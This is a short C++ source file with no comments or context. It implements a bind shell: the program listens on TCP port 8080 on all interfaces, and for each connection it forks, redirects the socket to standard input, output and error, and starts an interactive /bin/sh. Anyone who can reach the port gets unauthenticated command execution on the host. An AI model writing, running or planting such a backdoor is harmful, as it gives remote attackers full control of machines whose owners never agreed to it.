#include <netinet/in.h>
#include <sys/socket.h>
#include <unistd.h>
#include <cstdlib>
extern char** environ;
int main() {
  int server = socket(AF_INET, SOCK_STREAM, 0);

  sockaddr_in address = {0};
  address.sin_family = AF_INET;
  address.sin_addr.s_addr = INADDR_ANY;
  address.sin_port = htons(8080);

  bind(server, (struct sockaddr*)&address, sizeof(address));
  listen(server, 1);

  while (true) {
    int client = accept(server, nullptr, nullptr);

    if (fork() == 0) {
      dup2(client, STDOUT_FILENO);
      dup2(client, STDIN_FILENO);
      dup2(client, STDERR_FILENO);

      close(server);
      close(client);

      char* args[] = {(char*)"sh", (char*)"-i", nullptr};
      execve("/bin/sh", args, environ);

      exit(1);
    }
    close(client);
  }
  return 0;
}
